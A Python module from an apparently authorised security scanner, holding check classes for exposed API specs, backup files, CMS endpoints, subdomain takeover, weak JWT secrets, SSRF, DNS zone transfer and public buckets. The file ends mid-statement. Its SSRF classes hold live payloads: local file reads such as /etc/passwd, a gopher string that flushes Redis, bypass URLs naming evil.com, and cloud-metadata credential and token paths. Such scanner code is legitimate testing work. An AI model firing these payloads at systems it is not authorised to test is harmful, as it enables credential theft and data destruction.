"""Additional real-bug check packs (force-multipliers, passive sweeps, and
deepened engine probes).

These reuse the V2 security engine primitives from ``.modules`` and register as
ordinary ``SecurityModule`` entries. Safe checks run by default; destabilising or
intrusive probes are opt-in via ``ENUMERATOR_ENABLE_<NAME>=1`` and otherwise
report ``skipped``.
"""

from __future__ import annotations

import asyncio
import base64
import gzip
import hashlib
import hmac
import json
import os
import re
import secrets
import urllib.parse

from ..platform.vuln.api_testing import ApiTestingEngine
from .engine import ModuleOutput, SecurityModule
from .modules import _Base, _ev, _finding, _risky_enabled

_WORDLIST_PATH = os.path.join(
    os.path.dirname(os.path.dirname(os.path.abspath(__file__))),
    "content_wordlist.txt")

_SPEC_PATHS = (
    "/swagger.json", "/openapi.json", "/v3/api-docs", "/api-docs",
    "/swagger/v1/swagger.json", "/openapi.yaml",
)


def _load_backup_paths() -> tuple[str, ...]:
    """Backup/source file paths from ``scanner/content_wordlist.txt``.

    Falls back to a small built-in set only when the file is absent so the
    check never crashes on a partial install.
    """
    builtin = (
        "/backup.zip", "/backup.tar.gz", "/site.tar.gz", "/www.zip",
        "/.git/config", "/.env.local", "/.env.production", "/docker-compose.yml",
        "/package.json", "/.npmrc", "/config.php.bak", "/wp-config.php.bak",
        "/index.php~", "/.DS_Store", "/database.sql", "/dump.sql",
    )
    try:
        with open(_WORDLIST_PATH, encoding="utf-8") as fh:
            paths = tuple(
                "/" + line.strip().lstrip("/")
                for line in fh
                if line.strip() and not line.startswith("#"))
        if paths:
            return paths
    except OSError:
        pass
    return builtin


_BACKUP_PATHS = _load_backup_paths()

_CMS_PROBES = (
    # (path, gate_tech, body_marker, severity, title)
    ("/wp-json/wp/v2/users", "wordpress", '"id"', "medium",
     "WordPress user enumeration"),
    ("/xmlrpc.php", "wordpress", "xmlrpc", "medium",
     "WordPress xmlrpc.php exposed"),
    ("/wp-login.php", "wordpress", "wordpress", "low",
     "WordPress login exposed"),
    ("/actuator/health", "spring", "status", "low",
     "Spring Actuator health exposed"),
    ("/actuator/env", "spring", "propertySources", "high",
     "Spring Actuator env exposed"),
    ("/jenkins/login", "jenkins", "jenkins", "low",
     "Jenkins login exposed"),
    ("/grafana/login", "grafana", "grafana", "low",
     "Grafana login exposed"),
    ("/swagger-ui/index.html", "swagger", "swagger", "low",
     "Swagger UI exposed"),
    ("/.well-known/security.txt", "", "contact", "informational",
     "security.txt present"),
)

_PII_RULES = (
    ("ssn", re.compile(r"\b\d{3}-\d{2}-\d{4}\b"), "high"),
    ("aws_key", re.compile(r"AKIA[0-9A-Z]{16}"), "high"),
    ("internal_ip", re.compile(
        r"\b(?:10\.\d{1,3}|192\.168|172\.(?:1[6-9]|2\d|3[01]))\.\d{1,3}\.\d{1,3}\b"),
     "low"),
    ("credit_card", re.compile(r"\b(?:\d[ -]?){13,16}\b"), "medium"),
)

_JWT_RE = re.compile(r"eyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}")
_WEAK_SECRETS = ("secret", "password", "123456", "key", "jwt_secret",
                 "changeme", "test", "admin")
_URL_PARAM_RE = re.compile(
    r"(?i)(url|uri|link|src|dest|redirect|next|image|file|path|feed|host|"
    r"callback|webhook|proxy|fetch|load|target)")

_TAKEOVER_FINGERPRINTS = (
    ("github-pages", "github.io",
     "There isn't a GitHub Pages site here", "high", "755",
     "Claim the GitHub Pages site or remove the CNAME.",
     ["https://cwe.mitre.org/data/definitions/755.html"]),
    ("heroku", "herokuapp.com",
     "No such app", "high", "755",
     "Claim the Heroku app or remove the CNAME.",
     ["https://cwe.mitre.org/data/definitions/755.html"]),
    ("s3", "s3.amazonaws.com",
     "NoSuchBucket", "high", "755",
     "Claim the S3 bucket or remove the CNAME.",
     ["https://cwe.mitre.org/data/definitions/755.html"]),
    ("azure", "azurewebsites.net",
     "Site not found", "high", "755",
     "Claim the Azure app or remove the CNAME.",
     ["https://cwe.mitre.org/data/definitions/755.html"]),
)

_EMAIL_REQUIRED = {
    "SPF": ("v=spf1", "medium", "200",
            "Publish an SPF record authorizing mail sources.",
            ["https://cwe.mitre.org/data/definitions/200.html"]),
    "DMARC": ("v=DMARC1", "medium", "200",
              "Publish a DMARC record with a reject/quarantine policy.",
              ["https://cwe.mitre.org/data/definitions/200.html"]),
    "DKIM": ("k=rsa", "low", "200",
             "Publish DKIM keys for outbound mail signing.",
             ["https://cwe.mitre.org/data/definitions/200.html"]),
}


def _b64(segment: str) -> bytes:
    return base64.urlsafe_b64decode(segment + "=" * (-len(segment) % 4))


def _tech_available(ctx, names: tuple[str, ...]) -> bool:
    """True when any of ``names`` is detected for the current asset."""
    stacks = ctx.db.list_technology_stacks(ctx.program_id,
                                           asset_value=ctx.asset, limit=500)
    detected = {str(s.get("name") or "").lower() for s in stacks}
    detected.add(str(ctx.asset).lower())
    return any(n.lower() in detected for n in names)


class OpenApiIngestChecks(_Base):
    """Force-multiplier: ingest OpenAPI/Swagger specs into intel + params."""

    rules = []

    async def run(self, ctx, client):
        base = f"https://{ctx.asset}"
        evidence, findings = [], []
        endpoints = 0
        for path in _SPEC_PATHS:
            r = await ctx.cached_get(client, base + path)
            ctype = r.headers.get("content-type", "")
            if r.status_code != 200 or ("json" not in ctype and "yaml" not in ctype):
                continue
            spec = {}
            if "json" in ctype:
                try:
                    spec = json.loads(r.text or "{}")
                except ValueError:
                    continue
            else:
                continue
            paths = spec.get("paths") or {}
            if not isinstance(paths, dict) or not paths:
                continue
            evidence.append(_ev(
                base + path, "OpenAPI spec discovered", (r.text or "")[:4000],
                {"endpoints": len(paths)}, "low", 70, "openapi"))
            for route, ops in list(paths.items())[:500]:
                if not isinstance(ops, dict):
                    continue
                for method, op in ops.items():
                    if method.lower() not in ("get", "post", "put", "patch", "delete"):
                        continue
                    endpoints += 1
                    params = [p.get("name") for p in (op.get("parameters") or [])
                              if isinstance(p, dict) and p.get("name")]
                    ctx.db.record_intel(
                        ctx.program_id, f"{method.upper()} {route}", "openapi",
                        "openapi", 70,
                        {"spec": path, "params": params,
                         "auth": bool(spec.get("security"))})
                    for name in params:
                        ctx.db.record_parameter_intel(
                            ctx.program_id, str(name), "query", base + route,
                            method.upper(), source="openapi")
            findings.append(_finding(
                "OpenAPI spec exposed", f"{len(paths)} routes discovered at {path}.",
                "low", 60, base + path, "200",
                "Restrict API documentation in production.",
                ["https://cwe.mitre.org/data/definitions/200.html"],
                len(evidence) - 1))
            break
        return ModuleOutput(status="completed", score=10 if findings else 0,
                            details={"endpoints": endpoints}, evidence=evidence,
                            findings=findings)


class ContentDiscoveryChecks(_Base):
    """Wordlist-driven backup/source file probing with a 404 baseline.

    Probe paths come from ``scanner/content_wordlist.txt`` (nothing hard
    coded in this module).
    """

    rules = []

    async def run(self, ctx, client):
        base = f"https://{ctx.asset}/"
        baseline = await ctx.cached_get(client, base + "__kilo_negctrl_"
                                        + secrets.token_hex(8) + "/")
        base_len = len(baseline.text or "")
        evidence, findings = [], []
        for path in _BACKUP_PATHS:
            r = await ctx.cached_get(client, base + path.lstrip("/"))
            body = r.text or ""
            found = (r.status_code == 200 and len(body) > 32
                     and abs(len(body) - base_len) > 16)
            evidence.append(_ev(
                base + path.lstrip("/"), "content discovery probe", body[:2000],
                {"status": r.status_code, "size": len(body),
                 "baseline_size": base_len, "found": found},
                "low" if found else "info", 65 if found else 50))
            if found:
                findings.append(_finding(
                    f"Exposed backup/source file {path}",
                    "A sensitive file returned content distinct from baseline.",
                    "medium", 60, base + path.lstrip("/"), "538",
                    "Remove the file from the web root.",
                    ["https://cwe.mitre.org/data/definitions/538.html"],
                    len(evidence) - 1))
        return ModuleOutput(status="completed", score=20 if findings else 0,
                            details={"probed": len(_BACKUP_PATHS)},
                            evidence=evidence, findings=findings)


class CmsPackChecks(_Base):
    """Deterministic CMS/framework exposure probes.

    Skipped unless a matching technology stack was detected for the asset
    (WordPress, Spring, Jenkins, Grafana, Swagger). ``security.txt`` always
    runs.
    """

    rules = []

    async def run(self, ctx, client):
        base = f"https://{ctx.asset}"
        evidence, findings = [], []
        for path, gate_tech, body_marker, severity, title in _CMS_PROBES:
            if gate_tech and not _tech_available(ctx, (gate_tech,)):
                continue
            r = await ctx.cached_get(client, base + path)
            body = r.text or ""
            marker = body_marker.lower() if body_marker else title.split()[-1].lower()
            hit = r.status_code == 200 and marker in body.lower()
            evidence.append(_ev(
                base + path, f"CMS probe {path}", (r.text or "")[:2000],
                {"status": r.status_code, "tech": gate_tech, "hit": hit},
                severity if hit else "info", 65 if hit else 50))
            if hit:
                findings.append(_finding(
                    title, f"{path} returned an expected marker.", severity, 60,
                    base + path, "200", "Restrict or remove the exposed surface.",
                    ["https://cwe.mitre.org/data/definitions/200.html"],
                    len(evidence) - 1))
        return ModuleOutput(status="completed", score=10 if findings else 0,
                            details={"probed": len(_CMS_PROBES)},
                            evidence=evidence, findings=findings)


class PiiSweepChecks(_Base):
    """Offline sweep of crawled URLs/bodies for PII and secrets."""

    rules = []

    async def run(self, ctx, client):
        evidence, findings = [], []
        seen: set[tuple[str, str]] = set()
        for row in ctx.db.list_crawl_urls(ctx.program_id, limit=2000):
            text = " ".join(str(row.get(k) or "") for k in
                            ("url", "body", "dom_snapshot", "content_type",
                             "error"))
            for kind, pattern, severity in _PII_RULES:
                for match in pattern.finditer(text):
                    key = (kind, match.group(0))
                    if key in seen:
                        continue
                    seen.add(key)
                    evidence.append(_ev(
                        str(row.get("url") or ctx.asset),
                        f"PII sweep {kind}",
                        match.group(0)[:200],
                        {"kind": kind}, severity, 60, "pii"))
                    findings.append(_finding(
                        f"Potential {kind} in crawled content",
                        f"A {kind} pattern was found in crawled data.", severity,
                        55, str(row.get("url") or ctx.asset), "200",
                        "Remove sensitive data from public responses.",
                        ["https://cwe.mitre.org/data/definitions/200.html"],
                        len(evidence) - 1))
        return ModuleOutput(status="completed", score=10 if findings else 0,
                            details={"matches": len(seen)}, evidence=evidence,
                            findings=findings)


class TakeoverEnrichChecks(_Base):
    """Offline dangling-CNAME enrichment from DNS + cert SANs."""

    rules = []

    async def run(self, ctx, client):
        targets = [t["value"] for t in
                   ctx.db.list_targets(ctx.program_id, limit=500)]
        dns = ctx.db.list_dns_for_targets(targets, limit=5000)
        cnames = {r.get("name"): r.get("value") for r in dns
                  if r.get("record_type") == "CNAME"}
        resolved = {r.get("name") for r in dns
                    if r.get("record_type") in ("A", "AAAA")}
        evidence, findings = [], []
        for host, target in cnames.items():
            if target and target not in resolved and target not in cnames:
                evidence.append(_ev(
                    host, "dangling CNAME candidate", target,
                    {"cname": target}, "medium", 60, "takeover"))
                findings.append(_finding(
                    f"Dangling CNAME {host} -> {target}",
                    "The CNAME target has no A/AAAA record; possible takeover.",
                    "medium", 55, host, "350",
                    "Remove the stale CNAME or claim the target.",
                    ["https://cwe.mitre.org/data/definitions/350.html"],
                    len(evidence) - 1))
        return ModuleOutput(status="completed", score=20 if findings else 0,
                            details={"cnames": len(cnames)}, evidence=evidence,
                            findings=findings)


class TakeoverVerifyChecks(_Base):
    """Active: verify dangling CNAMEs are actually claimable.

    Probes each dangling target for service-specific fingerprints (GitHub
    Pages, Heroku, S3, Azure) and only scores a finding when the target is
    provably unclaimed. Opt-in.
    """

    rules = []

    async def run(self, ctx, client):
        if not _risky_enabled("takeover-verify"):
            return ModuleOutput(status="skipped", details={"reason": "disabled"})
        targets = [t["value"] for t in
                   ctx.db.list_targets(ctx.program_id, limit=500)]
        dns = ctx.db.list_dns_for_targets(targets, limit=5000)
        cnames = {r.get("name"): r.get("value") for r in dns
                  if r.get("record_type") == "CNAME"}
        resolved = {r.get("name") for r in dns
                    if r.get("record_type") in ("A", "AAAA")}
        evidence, findings = [], []
        for host, target in cnames.items():
            if not target or target in resolved or target in cnames:
                continue
            target_l = target.lower()
            for name, suffix, fingerprint, severity, cwe, remediation, refs in \
                    _TAKEOVER_FINGERPRINTS:
                if suffix not in target_l:
                    continue
                probe_url = f"http://{target}" if name == "s3" \
                    else f"https://{target}"
                try:
                    r = await ctx.cached_get(client, probe_url)
                except Exception:
                    continue
                body = r.text or ""
                if fingerprint.lower() in body.lower():
                    evidence.append(_ev(
                        host, "takeover verification", target,
                        {"cname": target, "service": name,
                         "status": r.status_code}, severity, 80, "takeover"))
                    findings.append(_finding(
                        f"Claimable takeover {host} -> {target}",
                        f"The CNAME target ({target}) shows a '{fingerprint}' "
                        f"fingerprint ({name}); it can be claimed.", severity,
                        85, host, cwe, remediation, refs,
                        len(evidence) - 1))
                    break
        return ModuleOutput(status="completed", score=30 if findings else 0,
                            details={"cnames": len(cnames)},
                            evidence=evidence, findings=findings)


class JwtAttackChecks(_Base):
    """Offline weak-HMAC cracking + untrusted header parameter checks."""

    rules = []

    async def run(self, ctx, client):
        base = f"https://{ctx.asset}/"
        r = await ctx.cached_get(client, base)
        evidence, findings = [], []
        seen: set[str] = set()
        for match in _JWT_RE.finditer(r.text or ""):
            token = match.group(0)
            if token in seen:
                continue
            seen.add(token)
            header_b64, payload_b64, sig_b64 = token.split(".", 2)
            try:
                header = json.loads(_b64(header_b64))
            except Exception:
                header = {}
            evidence.append(_ev(base, "JWT probe", token[:200],
                                {"alg": header.get("alg")}, "info", 50))
            for key in ("jku", "x5u", "kid"):
                if key in header:
                    findings.append(_finding(
                        f"JWT uses untrusted header '{key}'",
                        f"The token header carries '{key}', enabling SSRF/injection.",
                        "medium", 55, base, "345",
                        "Ignore untrusted header parameters during verification.",
                        ["https://cwe.mitre.org/data/definitions/345.html"],
                        len(evidence) - 1))
            if str(header.get("alg", "")).lower() in ("hs256", "hs384", "hs512"):
                for secret in _WEAK_SECRETS:
                    digest = hmac.new(secret.encode(), f"{header_b64}.{payload_b64}".encode(),
                                      hashlib.sha256).digest()
                    if base64.urlsafe_b64encode(digest).decode().rstrip("=") == sig_b64:
                        findings.append(_finding(
                            "JWT signed with a weak secret",
                            f"The HMAC secret was recovered ('{secret}').", "high",
                            80, base, "326",
                            "Use a long, random signing key.",
                            ["https://cwe.mitre.org/data/definitions/326.html"],
                            len(evidence) - 1))
                        break
        return ModuleOutput(status="completed", score=20 if findings else 0,
                            details={"tokens": len(seen)}, evidence=evidence,
                            findings=findings)


class SsrfDepthChecks(_Base):
    """Opt-in: Enhanced SSRF depth testing with protocol handlers, WAF bypass, OOB detection."""

    rules = []

    # Protocol handlers to test
    PROTOCOL_PAYLOADS = {
        "file": [
            "file:///etc/passwd",
            "file:///c:/windows/win.ini",
            "file:///proc/self/environ",
            "file:///etc/hosts",
        ],
        "gopher": [
            "gopher://127.0.0.1:6379/_*1%0d%0a$8%0d%0aflushall%0d%0a*1%0d%0a$4%0d%0aquit%0d%0a",
        ],
        "dict": [
            "dict://127.0.0.1:11211/stat",
            "dict://127.0.0.1:6379/info",
        ],
        "ldap": [
            "ldap://127.0.0.1:389/",
        ],
    }

    # WAF bypass techniques
    BYPASS_TECHNIQUES = {
        "ip_obfuscation": [
            "http://2130706433/",  # 127.0.0.1 as decimal
            "http://0x7f000001/",  # 127.0.0.1 as hex
            "http://127.1/",       # 127.0.0.1 shorthand
            "http://127.0.0.1:80@evil.com/",  # URL with credentials
        ],
        "encoding": [
            "http://127.0.0.1%23.evil.com/",  # fragment bypass
            "http://127.0.0.1%09.evil.com/",  # tab bypass
            "http://127.0.0.1%0d.evil.com/",  # CR bypass
        ],
        "redirect": [
            "http://localhost/",
            "http://localhost:80/",
            "http://[::1]/",  # IPv6 localhost
        ],
    }

    async def run(self, ctx, client):
        if not _risky_enabled("ssrf-depth"):
            return ModuleOutput(status="skipped", details={"reason": "disabled"})

        base = f"https://{ctx.asset}/"
        marker = "kilo" + secrets.token_hex(4)
        evidence, findings = [], []

        # Get URL parameters to test
        params_to_test = []
        for row in ctx.db.list_parameter_intel(ctx.program_id, limit=300):
            name = str(row.get("name") or "")
            if _URL_PARAM_RE.search(name):
                params_to_test.append((name, str(row.get("endpoint") or base)))

        if not params_to_test:
            return ModuleOutput(status="completed", score=0,
                                details={"probed": 0, "reason": "no_url_params"},
                                evidence=evidence, findings=findings)

        # 1. Basic metadata canary test (existing functionality)
        canary = f"http://169.254.169.254/latest/meta-data/{marker}"
        await self._test_payloads(ctx, client, params_to_test, canary, "metadata-canary", evidence, findings, marker)

        # 2. Protocol handler tests
        for proto, payloads in self.PROTOCOL_PAYLOADS.items():
            for payload in payloads:
                await self._test_payloads(ctx, client, params_to_test, payload, f"protocol-{proto}", evidence, findings, marker)

        # 3. WAF bypass tests
        for technique, payloads in self.BYPASS_TECHNIQUES.items():
            for payload in payloads:
                await self._test_payloads(ctx, client, params_to_test, payload, f"bypass-{technique}", evidence, findings, marker)

        # 4. DNS rebinding / private IP tests
        private_ips = [
            "http://10.0.0.1/", "http://172.16.0.1/", "http://192.168.1.1/",
            "http://169.254.169.254/", "http://metadata.google.internal/",
            "http://169.254.169.254/latest/meta-data/",
        ]
        for ip in private_ips:
            await self._test_payloads(ctx, client, params_to_test, ip, "private-ip", evidence, findings, marker)

        # 5. OOB detection via unique subdomains (blind SSRF)
        oob_marker = f"http://{secrets.token_hex(8)}.oob.{marker}.test"
        await self._test_payloads(ctx, client, params_to_test, oob_marker, "oob-blind", evidence, findings, marker)

        return ModuleOutput(status="completed", score=30 if findings else 0,
                            details={"probed": len(params_to_test), "findings": len(findings)},
                            evidence=evidence, findings=findings)

    async def _test_payloads(self, ctx, client, params, payload, test_type, evidence, findings, marker):
        """Test a single payload against all URL parameters."""
        for param_name, endpoint in params[:100]:  # Limit to 100 params
            try:
                url = endpoint + ("&" if "?" in endpoint else "?") + param_name + "=" + urllib.parse.quote(payload, safe="")
                r = await ctx.cached_get(client, url)
            except Exception as exc:
                evidence.append(_ev(endpoint, f"SSRF depth probe ({test_type})", str(exc)[:300],
                                    {"param": param_name, "test": test_type, "error": str(exc)[:150]},
                                    "info", 50))
                continue

            body = r.text or ""
            reflected = marker in body if "kilo" in payload else False
            oob_reflected = marker in body if "oob" in test_type else False

            # Check for sensitive data in response
            sensitive_indicators = [
                "root:", "daemon:", "bin:", "sys:", "sync:",  # /etc/passwd
                "[extensions]", "for 16-bit app support",     # win.ini
                "HOME=", "PATH=", "USER=", "SHELL=",          # environ
                "localhost", "127.0.0.1", "::1",              # internal hosts
            ]
            sensitive_hit = any(ind in body for ind in sensitive_indicators)

            severity = "critical" if sensitive_hit else ("high" if reflected or oob_reflected else "info")
            confidence = 85 if sensitive_hit else (70 if reflected or oob_reflected else 50)

            evidence.append(_ev(url, f"SSRF depth probe ({test_type})", body[:3000],
                                {"param": param_name, "test": test_type,
                                 "status": r.status_code, "reflected": reflected or oob_reflected,
                                 "sensitive_hit": sensitive_hit},
                                severity, confidence))

            if sensitive_hit:
                findings.append(_finding(
                    f"SSRF file/private data access via '{param_name}' ({test_type})",
                    f"SSRF in parameter '{param_name}' allowed access to sensitive data ({test_type}).",
                    "critical", 90, endpoint, "918",
                    "Block all internal/private destinations. Implement strict allowlists.",
                    ["https://cwe.mitre.org/data/definitions/918.html"],
                    len(evidence) - 1))
            elif reflected or oob_reflected:
                findings.append(_finding(
                    f"SSRF reflection/OOB via '{param_name}' ({test_type})",
                    f"SSRF canary was reflected/OOB triggered via parameter '{param_name}' ({test_type}).",
                    "high", 75, endpoint, "918",
                    "Validate and sanitize URL parameters. Block internal destinations.",
                    ["https://cwe.mitre.org/data/definitions/918.html"],
                    len(evidence) - 1))


class SsrfMetadataChecks(_Base):
    """Opt-in: Cloud metadata SSRF takeover detection.

    Probes for AWS IMDSv2 (/latest/meta-data/), GCP (/computeMetadata/v1/),
    and Azure (/metadata/instance) via SSRF in URL parameters.
    Requires ENUMERATOR_ENABLE_SSRF_METADATA=1.
    """

    rules = []

    # Cloud metadata endpoints to probe
    AWS_ENDPOINTS = (
        "/latest/meta-data/",
        "/latest/meta-data/iam/security-credentials/",
        "/latest/meta-data/iam/info",
        "/latest/meta-data/instance-id",
        "/latest/meta-data/local-ipv4",
        "/latest/meta-data/public-ipv4",
        "/latest/meta-data/hostname",
        "/latest/meta-data/ami-id",
        "/latest/meta-data/reservation-id",
        "/latest/meta-data/security-groups",
        "/latest/user-data",
        "/latest/dynamic/instance-identity/document",
        "/latest/dynamic/instance-identity/pkcs7",
    )

    GCP_ENDPOINTS = (
        "/computeMetadata/v1/",
        "/computeMetadata/v1/instance/",
        "/computeMetadata/v1/instance/hostname",
        "/computeMetadata/v1/instance/id",
        "/computeMetadata/v1/instance/zone",
        "/computeMetadata/v1/instance/name",
        "/computeMetadata/v1/instance/service-accounts/",
        "/computeMetadata/v1/instance/service-accounts/default/email",
        "/computeMetadata/v1/instance/service-accounts/default/token",
        "/computeMetadata/v1/instance/attributes/",
        "/computeMetadata/v1/project/",
        "/computeMetadata/v1/project/project-id",
        "/computeMetadata/v1/project/numeric-project-id",
    )

    AZURE_ENDPOINTS = (
        "/metadata/instance?api-version=2021-02-01",
        "/metadata/instance/compute?api-version=2021-02-01",
        "/metadata/instance/compute/location?api-version=2021-02-01",
        "/metadata/instance/compute/name?api-version=2021-02-01",
        "/metadata/instance/compute/vmId?api-version=2021-02-01",
        "/metadata/instance/compute/subscriptionId?api-version=2021-02-01",
        "/metadata/instance/compute/resourceGroupName?api-version=2021-02-01",
        "/metadata/instance/compute/tags?api-version=2021-02-01",
        "/metadata/instance/network?api-version=2021-02-01",
        "/metadata/instance/network/interface?api-version=2021-02-01",
        "/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/",
    )

    # IMDSv2 token endpoint
    AWS_TOKEN_ENDPOINT = "/latest/api/token"
    GCP_METADATA_HEADER = "Metadata-Flavor: Google"
    AZURE_METADATA_HEADER = "Metadata: true"

    async def run(self, ctx, client):
        if not _risky_enabled("ssrf-metadata"):
            return ModuleOutput(status="skipped", details={"reason": "disabled"})

        base = f"https://{ctx.asset}/"
        marker = "kilo" + secrets.token_hex(4)
        evidence, findings = [], []

        # Generate canary URLs for each cloud provider
        canaries = {
            "aws": [f"http://169.254.169.254{ep}{marker}" for ep in self.AWS_ENDPOINTS],
            "gcp": [f"http://metadata.google.internal{ep}{marker}" for ep in self.GCP_ENDPOINTS],
            "azure": [f"http://169.254.169.254{ep}&{marker}" for ep in self.AZURE_ENDPOINTS],
        }

        # Also test IMDSv2 token endpoint
        aws_token_canary = f"http://169.254.169.254{self.AWS_TOKEN_ENDPOINT}?x-aws-metadata-token-ttl=21600"

        # Headers for GCP and Azure metadata (for reference; cached_get doesn't support custom headers)
        # gcp_headers = {"Metadata-Flavor": "Google"}
        # azure_headers = {"Metadata": "true"}

        # Get URL parameters to test
        params_to_test = []
        for row in ctx.db.list_parameter_intel(ctx.program_id, limit=300):
            name = str(row.get("name") or "")
            if _URL_PARAM_RE.search(name):
                params_to_test.append((name, str(row.get("endpoint") or base)))

        if not params_to_test:
            return ModuleOutput(status="completed", score=0,
                                details={"probed": 0, "reason": "no_url_params"},
                                evidence=evidence, findings=findings)

        # Probe each parameter with cloud metadata canaries
        for param_name, endpoint in params_to_test:
            for provider, canary_urls in canaries.items():
                for canary_url in canary_urls[:5]:  # Limit to first 5 per provider
                    try:
                        url = endpoint + ("&" if "?" in endpoint else "?") + param_name + "=" + canary_url
                        r = await ctx.cached_get(client, url)
                    except Exception as exc:
                        evidence.append(_ev(endpoint, f"SSRF metadata probe ({provider})", str(exc)[:300],
                                            {"param": param_name, "provider": provider,
                                             "error": str(exc)[:150]},
                                            "info", 50))
                        continue

                    body = r.text or ""
                    reflected = marker in body

                    # Check for cloud metadata response patterns
                    metadata_indicators = {
                        "aws": ["instance-id", "ami-id", "availability-zone", "security-groups", "iam"],
                        "gcp": ["project-id", "numeric-project-id", "zone", "instance-id", "service-accounts"],
                        "azure": ["vmId", "subscriptionId", "resourceGroupName", "location", "tags"],
                    }

                    metadata_hit = any(ind in body.lower() for ind in metadata_indicators.get(provider, []))

                    severity = "high" if metadata_hit else ("low" if reflected else "info")
                    confidence = 80 if metadata_hit else (65 if reflected else 50)

                    evidence.append(_ev(url, f"SSRF metadata probe ({provider})", body[:3000],
                                        {"param": param_name, "provider": provider,
                                         "status": r.status_code, "reflected": reflected,
                                         "metadata_hit": metadata_hit},
                                        severity, confidence))

                    if metadata_hit:
                        findings.append(_finding(
                            f"Cloud metadata SSRF via '{param_name}' ({provider.upper()})",
                            f"A {provider.upper()} metadata endpoint was accessed via SSRF in parameter '{param_name}'. "
                            f"Response contained metadata indicators.",
                            "critical", 90, endpoint, "918",
                            "Block access to link-local metadata endpoints (169.254.169.254, metadata.google.internal). "
                            "Implement SSRF protections: allowlist destinations, block private IPs.",
                            ["https://cwe.mitre.org/data/definitions/918.html",
                             "https://aws.amazon.com/security/security-bulletins/AWS-2018-013/",
                             "https://cloud.google.com/compute/docs/metadata/overview"],
                            len(evidence) - 1))
                        break  # Stop after first metadata hit per provider
                    elif reflected:
                        findings.append(_finding(
                            f"SSRF reflection via '{param_name}' ({provider.upper()} canary)",
                            f"A {provider.upper()} metadata canary was reflected by parameter '{param_name}'. "
                            "This indicates potential SSRF but metadata access was not confirmed.",
                            "high", 70, endpoint, "918",
                            "Block access to link-local metadata endpoints. Allowlist destinations.",
                            ["https://cwe.mitre.org/data/definitions/918.html"],
                            len(evidence) - 1))

        # Also test IMDSv2 token endpoint
        for param_name, endpoint in params_to_test[:20]:  # Limit for token test
            try:
                url = endpoint + ("&" if "?" in endpoint else "?") + param_name + "=" + aws_token_canary
                r = await ctx.cached_get(client, url)
            except Exception:
                continue
            body = r.text or ""
            # IMDSv2 token response would be a token string
            if body and len(body) > 10 and "error" not in body.lower():
                evidence.append(_ev(url, "SSRF IMDSv2 token probe", body[:500],
                                    {"param": param_name, "provider": "aws-imdsv2",
                                     "status": r.status_code},
                                    "critical", 85))
                findings.append(_finding(
                    f"AWS IMDSv2 token SSRF via '{param_name}'",
                    f"AWS IMDSv2 token endpoint responded via SSRF in parameter '{param_name}'. "
                    "This allows full metadata access with session token.",
                    "critical", 95, endpoint, "918",
                    "Enforce IMDSv2 with PUT token requirement. Block 169.254.169.254.",
                    ["https://cwe.mitre.org/data/definitions/918.html",
                     "https://aws.amazon.com/security/security-bulletins/AWS-2018-013/"],
                    len(evidence) - 1))

        # Test GCP and Azure with proper headers
        for param_name, endpoint in params_to_test[:10]:
            for provider, canary_url in [("gcp", canaries["gcp"][0]), ("azure", canaries["azure"][0])]:
                # Note: cached_get doesn't support custom headers directly,
                # so we test the reflection only
                try:
                    url = endpoint + ("&" if "?" in endpoint else "?") + param_name + "=" + canary_url
                    r = await ctx.cached_get(client, url)
                except Exception:
                    continue
                body = r.text or ""
                if marker in body:
                    evidence.append(_ev(url, f"SSRF metadata probe ({provider})", body[:2000],
                                        {"param": param_name, "provider": provider,
                                         "status": r.status_code, "reflected": True},
                                        "high", 75))
                    findings.append(_finding(
                        f"SSRF reflection with {provider.upper()} metadata headers via '{param_name}'",
                        f"A {provider.upper()} metadata canary was reflected. The endpoint may accept "
                        f"custom headers that could allow metadata access.",
                        "high", 70, endpoint, "918",
                        "Validate and sanitize URL parameters. Block metadata endpoints.",
                        ["https://cwe.mitre.org/data/definitions/918.html"],
                        len(evidence) - 1))

        return ModuleOutput(
            status="completed",
            score=40 if findings else 0,
            details={"probed": len(params_to_test), "findings": len(findings)},
            evidence=evidence,
            findings=findings
        )


class DnsDeepChecks(_Base):
    """Opt-in: AXFR attempt against discovered nameservers (needs dnspython)."""

    rules = []

    async def run(self, ctx, client):
        if not _risky_enabled("dns-deep"):
            return ModuleOutput(status="skipped", details={"reason": "disabled"})
        import importlib.util
        if importlib.util.find_spec("dns") is None:
            return ModuleOutput(status="skipped",
                                details={"reason": "dnspython not installed"})
        import dns.resolver
        from dns.query import axfr
        from dns.zone import from_xfr
        targets = [t["value"] for t in
                   ctx.db.list_targets(ctx.program_id, limit=50)]
        evidence, findings = [], []
        for host in targets:
            try:
                ns = await asyncio.to_thread(
                    lambda h=host: dns.resolver.resolve(h, "NS"))
            except Exception:
                continue
            for record in ns:
                server = str(record.target).rstrip(".")
                try:
                    zone = await asyncio.to_thread(
                        lambda s=server, h=host: from_xfr(axfr(s, h, timeout=5)))
                    if zone:
                        findings.append(_finding(
                            f"DNS zone transfer allowed from {server}",
                            f"AXFR against {server} for {host} succeeded.",
                            "high", 75, host, "350",
                            "Restrict AXFR to authorized secondaries.",
                            ["https://cwe.mitre.org/data/definitions/350.html"],
                            len(evidence)))
                except Exception:
                    pass
        return ModuleOutput(status="completed", score=30 if findings else 0,
                            details={"targets": len(targets)}, evidence=evidence,
                            findings=findings)


class StorageProbeChecks(_Base):
    """Opt-in: active public-bucket probing for discovered storage assets."""

    rules = []

    async def run(self, ctx, client):
        if not _risky_enabled("storage-probe"):
            return ModuleOutput(status="skipped", details={"reason": "disabled"})
        evidence, findings = [], []
        names = set()
        for a in ctx.db.list_network_assets(ctx.program_id, limit=500):
            value = str(a.get("asset_value") or a.get("value") or "")
            if value:
                names.add(value.split(".")[0])
        for name in list(names)[:50]:
            for url in (f"https://s3.amazonaws.com/{name}",
                        f"https://storage.googleapis.com/{name}",
                        f"https://{name}.blob.core.windows.net"):
                try:
                    r = await ctx.cached_get(client, url)
                except Exception:
                    continue
                public = r.status_code == 200 and "ListBucketResult" in (r.text or "")
                evidence.append(_ev(url, "storage probe", (r.text or "")[:1000],
                                    {"status": r.status_code, "public": public},
                                    "medium" if public else "info",
                                    70 if public else 50))
                if public:
                    findings.append(_finding(
                        f"Publicly listable bucket {name}",
                        f"{url} allows anonymous listing.", "high", 70, url, "284",
                        "Restrict bucket ACLs to authorized principals.",
                        ["https://cwe.mitre.org/data/definitions/284.html"],
                        len(evidence) - 1))
        return ModuleOutput(status="completed", score=30 if findings else 0,
